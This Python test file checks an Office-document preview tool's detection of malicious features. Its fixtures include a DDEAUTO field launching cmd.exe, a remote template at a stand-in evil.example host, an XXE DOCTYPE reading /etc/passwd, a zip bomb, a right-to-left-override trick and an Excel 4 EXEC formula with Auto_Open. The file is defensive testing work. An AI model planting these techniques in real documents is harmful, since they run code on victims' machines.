import io
import zipfile

from analizator.preview.zipxml import Package, parse_xml, resolve
from tests.test_preview import kinds, preview

W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
REL = '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{}</Relationships>'


def rel(rid, typ, target, external=False):
    mode = ' TargetMode="External"' if external else ""
    return f'<Relationship Id="{rid}" Type="{R}/{typ}" Target="{target}"{mode}/>'


def package(files):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


def docx(extra=None):
    body = (f'<w:document {W}><w:body><w:p><w:r><w:t>Faktura</w:t><w:tab/><w:t>nr 7</w:t></w:r></w:p>'
            '<w:p><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText></w:r>'
            '<w:r><w:t>evil\u202etxt</w:t></w:r></w:p></w:body></w:document>')
    files = {
        "_rels/.rels": REL.format(rel("r1", "officeDocument", "word/document.xml")),
        "word/document.xml": body,
        "word/_rels/document.xml.rels": REL.format(
            rel("r2", "hyperlink", "https://example.org/", True)
            + rel("r3", "attachedTemplate", "http://evil.example/t.dotm", True)),
        "word/vbaProject.bin": b"\xd0\xcf\x11\xe0",
        "docProps/core.xml": '<cp:coreProperties xmlns:cp="x" xmlns:dc="d"><dc:creator>Jan</dc:creator>'
                             "</cp:coreProperties>",
    }
    files.update(extra or {})
    return package(files)


def test_docx_text_and_findings():
    p = preview(docx(), "f.docm")
    assert p.plugin == "office"
    props = dict(map(tuple, p.blocks[0]["items"]))
    assert props["type"] == "word" and props["creator"] == "Jan"
    found = {f["kind"]: f["severity"] for f in p.blocks[1]["items"]}
    assert found["vba_macros"] == "high" and found["field_ddeauto"] == "high"
    assert found["external_attachedTemplate"] == "high" and "external_hyperlink" not in found
    links = [b for b in p.blocks if b.get("title", "").startswith("External")][0]["rows"]
    assert ["hyperlink", "https://example.org/", "word/document.xml"] in links
    text = p.blocks[-1]["text"]
    assert text.startswith("Faktura\tnr 7\n") and "\\u202e" in text


def test_dtd_and_bombs_refused():
    bad = f'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaa">]><w:document {W}>&a;</w:document>'
    p = preview(docx({"word/document.xml": bad}), "d.docx")
    props = dict(map(tuple, p.blocks[0]["items"]))
    assert "DTD refused" in props["warning"]
    errors = []
    assert parse_xml(b'<!doctype x SYSTEM "file:///etc/passwd"><x/>', "n", errors) is None and errors
    big = package({"_rels/.rels": "<x/>", "big.bin": bytes(40 << 20)})
    pkg = Package(big)
    assert pkg.read("big.bin") is None and "larger than" in pkg.errors[0]
    assert kinds(preview(b"PK\x03\x04" + bytes(100), "x.docx"))[-1] == "error"
    assert resolve("xl/workbook.xml", "../customXml/item1.xml") == "customXml/item1.xml"


def xlsx():
    wb = (f'<workbook xmlns:r="{R}"><sheets><sheet name="Dane" sheetId="1" r:id="rId1"/>'
          '<sheet name="Ukryty" sheetId="2" state="veryHidden" r:id="rId2"/></sheets>'
          '<definedNames><definedName name="_xlnm.Auto_Open">Ukryty!$A$1</definedName></definedNames>'
          "</workbook>")
    s1 = ('<worksheet><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1"><v>12.5</v></c></row>'
          '<row r="3"><c r="C3"><f>SUM(B1:B2)</f><v>12.5</v></c><c r="D3" t="b"><v>1</v></c>'
          '<c r="E3" t="inlineStr"><is><t>inline</t></is></c></row></sheetData></worksheet>')
    s2 = '<worksheet><sheetData><row r="1"><c r="A1" t="str"><f>EXEC("calc")</f><v>x</v></c></row></sheetData></worksheet>'
    return package({
        "_rels/.rels": REL.format(rel("r1", "officeDocument", "/xl/workbook.xml")),
        "xl/workbook.xml": wb,
        "xl/_rels/workbook.xml.rels": REL.format(rel("rId1", "worksheet", "worksheets/sheet1.xml")
                                                 + rel("rId2", "worksheet", "worksheets/sheet2.xml")
                                                 + rel("rId3", "sharedStrings", "sharedStrings.xml")),
        "xl/sharedStrings.xml": "<sst><si><t>Kwota</t></si></sst>",
        "xl/worksheets/sheet1.xml": s1, "xl/worksheets/sheet2.xml": s2,
        "xl/macrosheets/sheet3.xml": "<x/>",
    })


def test_xlsx_sheets_values_formulas_and_findings():
    from analizator.preview import run as prun
    from analizator.preview.plugin import Options
    from analizator.preview.validate import Collector
    from tests.test_preview import MemSource

    p = preview(xlsx(), "k.xlsm")
    found = {f["kind"] for f in p.blocks[1]["items"]}
    assert {"sheet_veryHidden", "auto_open", "xlm_macros"} <= found
    by = {b.get("title"): b for b in p.blocks}
    assert by["Sheets"]["rows"][1] == [2, "Ukryty", "veryHidden", "xl/worksheets/sheet2.xml"]
    sheet = by["Sheet: Dane (cached values, nothing recalculated)"]
    assert sheet["columns"] == ["#", "A", "B", "C", "D", "E"]
    assert sheet["rows"][0] == [1, "Kwota", 12.5, None, None, None]
    assert sheet["rows"][2] == [3, None, None, 12.5, True, "inline"]
    assert by["Formulas in Dane (text only)"]["rows"] == [["C3", "=SUM(B1:B2)"]]
    col = Collector()
    prun.emit(prun.render(MemSource(xlsx(), "k.xlsm"), "office", Options(page=1)), "/k", col.add)
    second = col.result()
    assert [b for b in second.blocks if b["type"] == "nav"][0] == {"type": "nav", "page": 1, "pages": 2,
                                                                   "label": "sheet"}
    assert any(b.get("rows") == [["A1", '=EXEC("calc")']] for b in second.blocks)


def test_pptx_slides_text():
    slide = '<p:sld xmlns:a="a" xmlns:p="p"><a:p><a:r><a:t>Tytuł</a:t></a:r></a:p></p:sld>'
    data = package({"_rels/.rels": REL.format(rel("r1", "officeDocument", "ppt/presentation.xml")),
                    "ppt/presentation.xml": "<p/>", "ppt/slides/slide2.xml": slide,
                    "ppt/slides/slide10.xml": slide.replace("Tytuł", "Koniec")})
    p = preview(data, "s.pptx")
    text = p.blocks[-1]["text"]
    assert text.index("slide2.xml") < text.index("slide10.xml") and "Tytuł" in text and "Koniec" in text
